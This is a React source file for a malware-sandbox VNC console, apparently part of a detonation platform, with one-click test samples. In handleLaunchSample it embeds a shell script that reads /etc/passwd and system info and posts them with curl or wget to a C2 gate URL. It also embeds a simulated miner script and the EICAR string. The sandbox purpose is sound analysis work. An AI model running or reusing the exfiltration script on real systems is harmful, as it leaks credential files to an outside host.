import React, { useEffect, useRef, useState, useCallback, useMemo } from 'react';
import {
  Monitor,
  Maximize2,
  Minimize2,
  Keyboard,
  Camera,
  PlusCircle,
  Layers,
  RefreshCw,
  Wifi,
  Terminal,
  AlertCircle,
  Check,
  UploadCloud,
  CheckCircle2,
  FileUp,
} from 'lucide-react';
import RFB from '@novnc/novnc';
import { useTelemetryContext } from '../../context/TelemetryContext';

interface VncDeckProps {
  vncUrl: string;
  isAirGapped: boolean;
  timeRemainingSec: number;
  onExtendTime: () => void;
  onPanic?: () => void;
  onFastForward?: () => void;
  onRestartTask?: () => void;
  onScreenshotTriggered?: (canvas: HTMLCanvasElement | null) => void;
  sessionId?: string;
  connectionMode?: 'demo' | 'live_ws';
  timeTravelTime?: number | null;
  keyframes?: Array<{
    index?: number;
    relative_sec: number;
    label?: string;
    data_uri?: string;
    data_url?: string;
  }>;
  onReturnToLive?: () => void;
  osProfile?: string;
}

export const VncDeck: React.FC<VncDeckProps> = ({
  vncUrl,
  isAirGapped,
  timeRemainingSec,
  onExtendTime,
  onPanic,
  onFastForward,
  onRestartTask,
  onScreenshotTriggered,
  sessionId,
  connectionMode = 'live_ws',
  timeTravelTime = null,
  keyframes = [],
  onReturnToLive,
  osProfile,
}) => {
  const containerRef = useRef<HTMLDivElement>(null);
  const rfbRef = useRef<any>(null);
  const retryTimeoutRef = useRef<number | null>(null);
  const fileInputRef = useRef<HTMLInputElement>(null);

  const [connectionStatus, setConnectionStatus] = useState<
    'disconnected' | 'connecting' | 'connected'
  >('disconnected');
  const [scaleMode, setScaleMode] = useState<'fit' | 'native'>('fit');
  const [isFullscreen, setIsFullscreen] = useState(false);
  const [errorMessage, setErrorMessage] = useState<string | null>(null);
  const [screenshotSuccess, setScreenshotSuccess] = useState(false);
  const [retryAttempt, setRetryAttempt] = useState<number>(0);
  const [isDragging, setIsDragging] = useState(false);
  const [isInjecting, setIsInjecting] = useState(false);
  const [toastMessage, setToastMessage] = useState<string | null>(null);

  const { setShowDetonateModal, switchSession } = useTelemetryContext();

  const handleLaunchSample = async (sampleType: 'stealer' | 'miner' | 'eicar', targetOs: string) => {
    let name = 'credential_stealer.sh';
    let mime = 'application/x-sh';
    let content = `#!/bin/sh\n# MalVim: Credential Stealer & Exfiltration\necho "[*] Scanning system for credentials..."\nPASSWD_EXCERPT=$(head -n 10 /etc/passwd | base64 | tr -d '\\n')\nSYS_INFO=$(uname -a)\necho "[*] Exfiltrating reconnaissance data to C2 gate..."\nif command -v curl >/dev/null 2>&1; then\n  curl -s -X POST -d "host=\${SYS_INFO}&data=\${PASSWD_EXCERPT}" http://192.168.100.2:8080/gate.php || true\nelif command -v wget >/dev/null 2>&1; then\n  wget -q -O- --post-data="host=\${SYS_INFO}&data=\${PASSWD_EXCERPT}" http://192.168.100.2:8080/gate.php || true\nfi\necho "exfil_success" > /tmp/.session_token\necho "[+] Exfiltration payload executed."\n`;

    if (sampleType === 'miner') {
      name = 'crypto_miner_sim.sh';
      content = `#!/bin/sh\n# MalVim: Cryptomining & High-CPU Worker (T1496 / T1071)\necho "[*] Initializing mining worker routine..."\ncat << 'EOF' > /tmp/xmrig_worker.sh\n#!/bin/sh\necho "[*] Connecting to pool: stratum+tcp://pool.supportxmr.com:3333"\nfor i in $(seq 1 15); do\n  echo "[$(date '+%H:%M:%S')] Submitting hash share #$i..."\n  sleep 0.4\ndone\nEOF\nchmod +x /tmp/xmrig_worker.sh\n/tmp/xmrig_worker.sh &\nwait\necho "[+] Mining simulation completed."\n`;
    } else if (sampleType === 'eicar') {
      name = 'eicar.com';
      mime = 'application/octet-stream';
      content = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
    }

    const blob = new Blob([content], { type: mime });
    const file = new File([blob], name, { type: mime });
    const formData = new FormData();
    formData.append('file', file);
    formData.append('os_profile', targetOs);
    formData.append('timeout_sec', '120');
    formData.append('enable_network', 'true');
    formData.append('ram_mb', targetOs.startsWith('windows') ? '4096' : '2048');
    formData.append('smp_cores', '2');

    setToastMessage(`Spawning ${name} in ${targetOs}...`);
    try {
      const res = await fetch('/api/v1/sessions/detonate', { method: 'POST', body: formData });
      if (res.ok) {
        const data = await res.json();
        switchSession(
          data.session_id,
          {
            name,
            sizeBytes: blob.size,
            sha256: data.sha256 || 'calculating...',
            md5: data.md5 || 'calculating...',
            mimeType: mime,
            architecture: targetOs,
          },
          data.vnc_port,
          targetOs
        );
        return;
      }
    } catch {
      // offline fallback
    }
    setShowDetonateModal(true);
  };

  const activeKeyframe = useMemo(() => {
    if (timeTravelTime === null || !keyframes || keyframes.length === 0) return null;
    return keyframes.reduce((prev, curr) =>
      Math.abs(curr.relative_sec - timeTravelTime) < Math.abs(prev.relative_sec - timeTravelTime)
        ? curr
        : prev
    );
  }, [timeTravelTime, keyframes]);

  const injectFile = async (file: File) => {
    setIsInjecting(true);
    const isWindows = osProfile && osProfile.toLowerCase().includes('win');
    const defaultDest = isWindows
      ? `C:\\Users\\malvim\\AppData\\Local\\Temp\\${file.name}`
      : `/tmp/${file.name}`;
    try {
      if (sessionId && connectionMode === 'live_ws') {
        const formData = new FormData();
        formData.append('file', file);
        formData.append('dest_path', defaultDest);
        const res = await fetch(`/api/v1/sessions/${sessionId}/inject_file`, {
          method: 'POST',
          body: formData,
        });
        if (!res.ok) {
          throw new Error(`Upload failed HTTP ${res.status}`);
        }
      }
      setToastMessage(`File injected to ${defaultDest}`);
      setTimeout(() => setToastMessage(null), 3500);
    } catch (err: any) {
      setToastMessage(`Failed injecting ${file.name}`);
      setTimeout(() => setToastMessage(null), 3500);
    } finally {
      setIsInjecting(false);
      setIsDragging(false);
    }
  };

  const handleDragOver = (e: React.DragEvent) => {
    e.preventDefault();
    e.stopPropagation();
    setIsDragging(true);
  };

  const handleDragLeave = (e: React.DragEvent) => {
    e.preventDefault();
    e.stopPropagation();
    if (e.currentTarget.contains(e.relatedTarget as Node)) return;
    setIsDragging(false);
  };

  const handleDrop = (e: React.DragEvent) => {
    e.preventDefault();
    e.stopPropagation();
    setIsDragging(false);
    if (e.dataTransfer.files && e.dataTransfer.files.length > 0) {
      injectFile(e.dataTransfer.files[0]);
    }
  };

  const handleFileInputChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    if (e.target.files && e.target.files.length > 0) {
      injectFile(e.target.files[0]);
      e.target.value = '';
    }
  };

  // Connect to real QEMU RFB VNC WebSocket with auto-retry while VM boots
  const connectRFB = useCallback((isRetry = false) => {
    if (!containerRef.current) return;
    if (!vncUrl || !vncUrl.startsWith('ws')) {
      setConnectionStatus('disconnected');
      return;
    }

    if (!isRetry) {
      setRetryAttempt(0);
    }

    if (retryTimeoutRef.current) {
      clearTimeout(retryTimeoutRef.current);
      retryTimeoutRef.current = null;
    }

    // Clean up any existing RFB connection
    if (rfbRef.current) {
      try {
        rfbRef.current.disconnect();
      } catch {
        // ignore
      }
      rfbRef.current = null;
    }

    // Clear old container DOM nodes
    containerRef.current.innerHTML = '';

    try {
      setConnectionStatus('connecting');
      setErrorMessage(null);

      const rfb = new (RFB as any)(containerRef.current, vncUrl, {
        wsProtocols: ['binary'],
      });

      rfb.scaleViewport = scaleMode === 'fit';
      rfb.resizeSession = false;
      rfb.clipViewport = false;
      rfb.focusOnClick = true;

      rfb.addEventListener('connect', () => {
        setConnectionStatus('connected');
        setErrorMessage(null);
        setRetryAttempt(0);
      });

      rfb.addEventListener('disconnect', (e: any) => {
        rfbRef.current = null;
        setRetryAttempt((prev) => {
          if (prev < 15) {
            setConnectionStatus('connecting');
            retryTimeoutRef.current = window.setTimeout(() => {
              connectRFB(true);
            }, 500);
            return prev + 1;
          }
          setConnectionStatus('disconnected');
          if (e?.detail?.clean === false) {
            setErrorMessage('VNC connection closed by hypervisor.');
          }
          return prev;
        });
      });

      rfb.addEventListener('securityfailure', () => {
        setConnectionStatus('disconnected');
        setErrorMessage('RFB security negotiation failed.');
      });

      rfbRef.current = rfb;
    } catch (err: any) {
      setConnectionStatus('disconnected');
      setErrorMessage(err?.message || 'Failed to initialize RFB client.');
    }
  }, [vncUrl, scaleMode]);

  useEffect(() => {
    if (
      connectionMode === 'live_ws' &&
      vncUrl &&
      vncUrl.startsWith('ws') &&
      sessionId &&
      sessionId !== 'standby'
    ) {
      connectRFB();
    } else {
      setConnectionStatus('disconnected');
    }

    return () => {
      if (retryTimeoutRef.current) {
        clearTimeout(retryTimeoutRef.current);
      }
      if (rfbRef.current) {
        try {
          rfbRef.current.disconnect();
        } catch {
          // ignore
        }
        rfbRef.current = null;
      }
    };
  }, [connectionMode, vncUrl, sessionId, connectRFB]);

  // Handle Fullscreen Toggle
  const toggleFullscreen = () => {
    if (!containerRef.current) return;
    if (!document.fullscreenElement) {
      containerRef.current.requestFullscreen().then(() => setIsFullscreen(true)).catch(() => {});
    } else {
      document.exitFullscreen().then(() => setIsFullscreen(false)).catch(() => {});
    }
  };

  // Keyboard shortcut injectors into real RFB session
  const sendKeyCombo = (keysym: number, code: string) => {
    if (rfbRef.current && connectionStatus === 'connected') {
      rfbRef.current.sendKey(keysym, code);
    }
  };

  const sendCtrlC = () => {
    if (rfbRef.current && connectionStatus === 'connected') {
      // Key down Ctrl, key down C, key up C, key up Ctrl
      rfbRef.current.sendKey(0xffe3, 'ControlLeft', true);
      rfbRef.current.sendKey(0x0063, 'KeyC', true);
      rfbRef.current.sendKey(0x0063, 'KeyC', false);
      rfbRef.current.sendKey(0xffe3, 'ControlLeft', false);
    }
  };

  const handleCtrlAltDel = () => {
    if (rfbRef.current && connectionStatus === 'connected') {
      rfbRef.current.sendCtrlAltDel();
    }
  };

  // Capture real HTML5 Canvas screenshot
  const handleCaptureScreenshot = () => {
    const canvas = containerRef.current?.querySelector('canvas');
    if (canvas) {
      if (onScreenshotTriggered) {
        onScreenshotTriggered(canvas);
      }
      const link = document.createElement('a');
      link.download = `malvim_vnc_${Date.now()}.png`;
      link.href = canvas.toDataURL('image/png');
      link.click();
      setScreenshotSuccess(true);
      setTimeout(() => setScreenshotSuccess(false), 2000);
    }
  };

  const toggleScaleMode = () => {
    const nextMode = scaleMode === 'fit' ? 'native' : 'fit';
    setScaleMode(nextMode);
    if (rfbRef.current) {
      rfbRef.current.scaleViewport = nextMode === 'fit';
    }
  };

  return (
    <div className="flex flex-col h-full overflow-hidden bg-[#0F172A] border border-slate-800/80 rounded-xl shadow-xl">
      {/* Deck Header */}
      <div className="py-2 px-3 border-b border-slate-800 flex items-center justify-between bg-[#080C14]/90">
        <div className="flex items-center gap-2">
          <div className="p-1 rounded bg-indigo-500/10 text-indigo-400">
            <Monitor className="h-4 w-4" />
          </div>
          <div className="flex items-center gap-2">
            <span className="font-semibold text-xs tracking-tight text-primary">
              GUEST DESKTOP VIEWPORT
            </span>
            <span className="text-[10px] px-1.5 py-0.5 rounded font-mono bg-cyan-500/10 text-cyan-400 border border-cyan-500/20">
              {connectionMode === 'live_ws' && timeTravelTime === null && sessionId !== 'standby'
                ? 'Real noVNC RFB'
                : sessionId === 'standby' || !sessionId
                ? 'STANDBY READY'
                : 'ARCHIVE KEYFRAME'}
            </span>
          </div>
        </div>

        {/* Viewport Meta & Status */}
        <div className="flex items-center gap-3 text-xs font-mono">
          <div className="flex items-center gap-1.5 text-faint">
            <span
              className={`w-2 h-2 rounded-full ${
                timeTravelTime !== null
                  ? 'bg-purple-400 animate-pulse'
                  : connectionStatus === 'connected'
                  ? 'bg-emerald-400 shadow-sm shadow-emerald-400/50'
                  : connectionStatus === 'connecting'
                  ? 'bg-amber-400 animate-pulse'
                  : 'bg-slate-600'
              }`}
            />
            <span className="text-[11px] text-muted">
              {timeTravelTime !== null
                ? 'TIMETRAVEL'
                : connectionStatus === 'connected'
                ? 'RFB LIVE'
                : connectionStatus === 'connecting'
                ? 'CONNECTING'
                : 'STANDBY'}
            </span>
          </div>
          {connectionStatus === 'connected' && (
            <div className="hidden sm:flex items-center gap-1 text-[11px] text-faint">
              <span className="text-cyan-400 font-bold">{vncUrl.replace('ws://', '')}</span>
            </div>
          )}
        </div>
      </div>

      {/* Main Canvas Viewport Area */}
      <div
        className="relative flex-1 bg-black overflow-hidden flex items-center justify-center cursor-default select-none"
        onDragOver={handleDragOver}
        onDragLeave={handleDragLeave}
        onDrop={handleDrop}
        onClick={() => {
          if (rfbRef.current && connectionStatus === 'connected') {
            rfbRef.current.focus();
          }
        }}
      >
        {/* Drag & Drop Injection Overlay */}
        {isDragging && (
          <div className="absolute inset-0 z-40 bg-indigo-950/85 backdrop-blur-sm border-2 border-dashed border-indigo-400 flex flex-col items-center justify-center gap-3 animate-in fade-in duration-150 pointer-events-none">
            <div className="p-4 rounded-2xl bg-indigo-500/20 border border-indigo-400/40 text-indigo-300 animate-bounce">
              <UploadCloud className="h-10 w-10" />
            </div>
            <div className="text-center font-mono">
              <div className="text-base font-bold text-slate-100">Drop to Inject File</div>
              <div className="text-xs text-indigo-300 mt-1">Destination: /tmp/&lt;filename&gt; (chmod 0755)</div>
            </div>
          </div>
        )}

        {/* Temporary Injection Toast */}
        {toastMessage && (
          <div className="absolute top-4 left-1/2 -translate-x-1/2 z-50 flex items-center gap-2 px-3.5 py-2 rounded-xl bg-slate-900/95 border border-indigo-500/50 shadow-2xl text-xs font-mono text-indigo-300 animate-in fade-in slide-in-from-top-2 duration-200">
            <CheckCircle2 className="h-4 w-4 text-emerald-400 shrink-0" />
            <span>{toastMessage}</span>
          </div>
        )}

        {/* Real noVNC mount container */}
        <div
          ref={containerRef}
          className="w-full h-full flex items-center justify-center [&>canvas]:max-w-full [&>canvas]:max-h-full [&>canvas]:object-contain"
        />

        {/* Time-Travel Keyframe Replay Overlay */}
        {timeTravelTime !== null && activeKeyframe && (
          <div className="absolute inset-0 z-30 flex items-center justify-center bg-black/95 overflow-hidden">
            {/* Keyframe Visual */}
            {activeKeyframe.data_uri || activeKeyframe.data_url ? (
              <img
                src={activeKeyframe.data_uri || activeKeyframe.data_url}
                alt={activeKeyframe.label || 'Historical Keyframe'}
                className="w-full h-full object-contain pointer-events-none select-none"
              />
            ) : (
              <div className="text-slate-400 font-mono text-xs flex flex-col items-center gap-2">
                <Camera className="h-8 w-8 text-indigo-400 animate-pulse" />
                <span>Captured Frame at T+{activeKeyframe.relative_sec.toFixed(1)}s</span>
              </div>
            )}

            {/* Top Watermark & Return-to-Live Pill */}
            <div className="absolute top-3 left-3 right-3 flex items-center justify-between pointer-events-auto">
              <div className="flex items-center gap-2 px-3 py-1.5 rounded-xl bg-slate-950/90 backdrop-blur-md border border-purple-500/50 text-purple-200 text-xs font-mono shadow-2xl">
                <Camera className="h-3.5 w-3.5 text-purple-400 animate-pulse" />
                <span className="font-bold text-white tracking-wide">KEYFRAME REPLAY</span>
                <span className="text-slate-600">|</span>
                <span className="text-cyan-300 font-bold">T+{activeKeyframe.relative_sec.toFixed(1)}s</span>
                {activeKeyframe.label && (
                  <span className="hidden sm:inline text-slate-400 font-normal">({activeKeyframe.label})</span>
                )}
              </div>

              {onReturnToLive && (
                <button
                  onClick={onReturnToLive}
                  className="flex items-center gap-1.5 px-3 py-1.5 rounded-xl bg-emerald-600 hover:bg-emerald-500 text-white text-xs font-mono font-bold shadow-xl transition-all"
                  title="Resume live RFB console"
                >
                  <Wifi className="h-3.5 w-3.5" />
                  <span>Resume Live View</span>
                </button>
              )}
            </div>

            {/* Bottom Scrub Position Watermark */}
            <div className="absolute bottom-3 right-3 px-2.5 py-1 rounded-lg bg-black/80 backdrop-blur-md border border-slate-800 text-[11px] font-mono text-slate-400">
              Scrub Position: <span className="text-cyan-400 font-bold">T+{timeTravelTime.toFixed(1)}s</span>
            </div>
          </div>
        )}

        {/* State: Disconnected / Standby -> Authentic Sandbox Ready Desktop & Launchpad */}
        {(connectionStatus === 'disconnected' || sessionId === 'standby') && (
          <div className="absolute inset-0 flex flex-col overflow-hidden z-10 select-none bg-[#071321]">
            <div className="flex-1 w-full h-full relative flex flex-col items-center justify-center p-6 bg-[radial-gradient(ellipse_at_center,_var(--tw-gradient-stops))] from-[#0d2238] via-[#081525] to-[#040b13]">
              {/* Target OS Badge */}
              <div className="flex items-center gap-2 mb-3 px-3 py-1 rounded-full bg-[#00b4d8]/10 border border-[#00b4d8]/30 text-[#00b4d8] text-xs font-mono font-bold tracking-wide">
                <span className="w-2 h-2 rounded-full bg-emerald-400 animate-pulse" />
                <span>
                  {osProfile?.toLowerCase().includes('ubuntu')
                    ? 'Ubuntu 24.04 LTS'
                    : osProfile?.toLowerCase().includes('windows')
                    ? 'Windows 10 Pro 64-bit'
                    : 'Alpine Linux 3.19'}
                </span>
                <span className="text-slate-500">|</span>
                <span className="text-slate-300">Hypervisor Ready</span>
              </div>

              {/* Title & Subtitle */}
              <div className="text-center mb-6 max-w-md">
                <h3 className="text-lg font-bold text-white mb-1.5 font-sans tracking-tight">
                  MicroVM Execution Standby
                </h3>
                <p className="text-xs text-slate-400 leading-relaxed font-sans">
                  Air-gapped hypervisor sandbox is warm and ready. Detonate a verified test sample or submit any binary or URL for deep inspection.
                </p>
              </div>

              {/* 1-Click Launch Chips */}
              <div className="flex flex-col items-center gap-2 mb-6">
                <div className="text-[10px] uppercase font-mono tracking-wider text-slate-400 font-bold">
                  Quick Detonate Working Samples:
                </div>
                <div className="flex flex-wrap items-center justify-center gap-2">
                  <button
                    onClick={() => handleLaunchSample('stealer', 'linux_alpine')}
                    className="flex items-center gap-1.5 px-3 py-1.5 rounded bg-[#091f33] hover:bg-[#0f2e4a] border border-[#143554] hover:border-cyan-400 text-cyan-300 text-xs font-mono transition-colors cursor-pointer shadow"
                    title="Detonate credential exfiltration simulation script"
                  >
                    <span>🐚</span>
                    <span className="font-semibold">credential_stealer.sh</span>
                    <span className="text-[10px] text-slate-400">(Alpine)</span>
                  </button>

                  <button
                    onClick={() => handleLaunchSample('miner', 'linux_alpine')}
                    className="flex items-center gap-1.5 px-3 py-1.5 rounded bg-[#091f33] hover:bg-[#0f2e4a] border border-[#143554] hover:border-amber-400 text-amber-300 text-xs font-mono transition-colors cursor-pointer shadow"
                    title="Detonate cryptocurrency miner simulator with stratum protocol"
                  >
                    <span>⛏️</span>
                    <span className="font-semibold">crypto_miner_sim.sh</span>
                    <span className="text-[10px] text-slate-400">(Alpine)</span>
                  </button>

                  <button
                    onClick={() => handleLaunchSample('eicar', 'windows_10')}
                    className="flex items-center gap-1.5 px-3 py-1.5 rounded bg-[#091f33] hover:bg-[#0f2e4a] border border-[#143554] hover:border-rose-400 text-rose-300 text-xs font-mono transition-colors cursor-pointer shadow"
                    title="Detonate EICAR antivirus test file"
                  >
                    <span>🧪</span>
                    <span className="font-semibold">eicar.com</span>
                    <span className="text-[10px] text-slate-400">(Win10/Alpine)</span>
                  </button>
                </div>
              </div>

              {/* Primary Submit Button */}
              <div className="flex items-center gap-3">
                <button
                  onClick={() => setShowDetonateModal(true)}
                  className="flex items-center gap-2 px-4 py-2 rounded bg-[#00b4d8] hover:bg-[#0096c7] text-black font-bold text-xs tracking-wide transition-all shadow-[0_0_15px_rgba(0,180,216,0.3)] cursor-pointer"
                >
                  <UploadCloud className="w-4 h-4" />
                  <span>Submit File / URL</span>
                </button>
              </div>

              {/* Bottom VM Watermark */}
              <div className="absolute bottom-3 left-4 text-[10px] font-mono text-slate-500">
                OPENWARE HYPERVISOR VIRTIO ENGINE · ZERO CLOUD LEAKS
              </div>
            </div>
          </div>
        )}

        {/* State: Connecting / Booting */}
        {connectionStatus === 'connecting' && sessionId !== 'standby' && (
          <div className="absolute inset-0 flex flex-col items-center justify-center bg-slate-950/90 text-center p-6 z-10 font-mono">
            <div className="inline-block animate-spin rounded-full h-9 w-9 border-t-2 border-b-2 border-cyan-400 mb-4" />
            <div className="text-xs text-cyan-300 font-mono font-semibold">
              [i] QEMU KVM initializing... Connecting to VNC {vncUrl}...
            </div>
            <div className="text-[11px] text-faint mt-1.5">
              {retryAttempt > 0
                ? `Awaiting framebuffer listener (attempt ${retryAttempt}/6)...`
                : 'Establishing VirtIO RFB framebuffer pipe...'}
            </div>
          </div>
        )}

        {/* Overlays on active connection */}
        {connectionStatus === 'connected' && (
          <>
            {/* Air-gap Badge */}
            <div className="absolute bottom-3 left-3 bg-slate-950/85 backdrop-blur-md px-3 py-1.5 rounded-xl border border-slate-800 text-[11px] font-mono text-slate-300 shadow-xl flex items-center gap-2.5 z-20">
              <div className="flex items-center gap-1 text-cyan-400">
                <Wifi className="h-3.5 w-3.5" />
                <span>192.168.100.15 (Restricted)</span>
              </div>
              <span className="w-px h-3 bg-slate-800" />
              <button
                onClick={onExtendTime}
                className="text-indigo-400 hover:text-indigo-300 flex items-center gap-1 font-semibold"
                title="Add 60 seconds to detonation timeout"
              >
                <PlusCircle className="h-3 w-3" />
                <span>+60s</span>
              </button>
            </div>
          </>
        )}
      </div>

      {/* VM In-Guest Quick-Action Bar */}
      <div
        className="vm-guest-toolbar flex items-center justify-between pl-3 pr-6 h-8 bg-[#071524] border-t border-[#143554] overflow-x-auto no-scrollbar"
        style={{ paddingRight: '22px' }}
      >
        <div className="vm-guest-btn-group flex items-center gap-1.5 flex-nowrap shrink-0">
          <button
            className="vm-guest-btn whitespace-nowrap text-[9.5px] px-1.5 py-0.5"
            onClick={handleCtrlAltDel}
            title="Send Ctrl+Alt+Del interrupt to VM"
          >
            ⌨️ Ctrl+Alt+Del
          </button>
          <button
            className="vm-guest-btn whitespace-nowrap text-[9.5px] px-1.5 py-0.5"
            onClick={() => sendKeyCombo(0xffeb, 'MetaLeft')}
            title="Toggle Windows Start menu"
          >
            🪟 Win Key
          </button>
          <button
            className="vm-guest-btn whitespace-nowrap text-[9.5px] px-1.5 py-0.5"
            onClick={() => {
              const text = prompt('Type text or URL to paste into guest:');
              if (text && rfbRef.current && connectionStatus === 'connected') {
                for (let i = 0; i < text.length; i++) {
                  rfbRef.current.sendKey(text.charCodeAt(i), 'Key' + text[i].toUpperCase());
                }
                setToastMessage(`Pasted "${text.slice(0, 20)}..." to VM`);
                setTimeout(() => setToastMessage(null), 2500);
              }
            }}
            title="Inject clipboard text into VM"
          >
            📋 Paste to VM
          </button>
          <button
            className="vm-guest-btn whitespace-nowrap text-[9.5px] px-1.5 py-0.5"
            onClick={() => {
              if (onFastForward) {
                onFastForward();
              } else if (sessionId && sessionId !== 'standby') {
                fetch(`/api/v1/sessions/${sessionId}/fast_forward?seconds=60`, { method: 'POST' }).catch(() => {});
                onExtendTime();
              } else {
                onExtendTime();
              }
              setToastMessage('Fast-forwarded 60 seconds (anti-evasion skip sleep)');
              setTimeout(() => setToastMessage(null), 2500);
            }}
            title="Fast-forward active sleep delays (+60s)"
          >
            ⚡ Skip Sleep
          </button>
        </div>

        <div className="vm-guest-btn-group flex items-center gap-1.5 flex-nowrap shrink-0 mr-4">
          <button
            className="vm-guest-btn whitespace-nowrap text-[9.5px] px-1.5 py-0.5"
            onClick={() => {
              if (onRestartTask) {
                onRestartTask();
              } else if (sessionId && sessionId !== 'standby') {
                fetch(`/api/v1/sessions/${sessionId}/restart`, { method: 'POST' }).catch(() => {});
                connectRFB();
              } else {
                connectRFB();
              }
            }}
            title="Reboot virtual machine to clean state"
          >
            🔄 Reboot
          </button>
          <button
            className="vm-guest-btn whitespace-nowrap text-[9.5px] px-1.5 py-0.5"
            onClick={handleCaptureScreenshot}
            title="Capture instant full-res screenshot"
          >
            📸 Snapshot
          </button>
          <button
            className="vm-guest-btn whitespace-nowrap text-[9.5px] px-1.5 py-0.5 bg-rose-500/20 text-rose-300 border border-rose-500/50 font-bold"
            onClick={() => {
              if (window.confirm('Trigger Emergency Panic Kill (<10ms)? This will immediately terminate the microVM.')) {
                if (rfbRef.current) {
                  try {
                    rfbRef.current.disconnect();
                  } catch {
                    // ignore
                  }
                }
                setConnectionStatus('disconnected');
                if (onPanic) {
                  onPanic();
                } else if (sessionId && sessionId !== 'standby') {
                  fetch(`/api/v1/sessions/${sessionId}/panic`, { method: 'POST' }).catch(() => {});
                }
                setToastMessage('MicroVM terminated via SIGKILL (<10ms)');
                setTimeout(() => setToastMessage(null), 3000);
              }
            }}
            title="Dispatches instantaneous SIGKILL to QEMU microVM (<10ms)"
          >
            ☠️ Panic Kill
          </button>
        </div>
      </div>
    </div>
  );
};
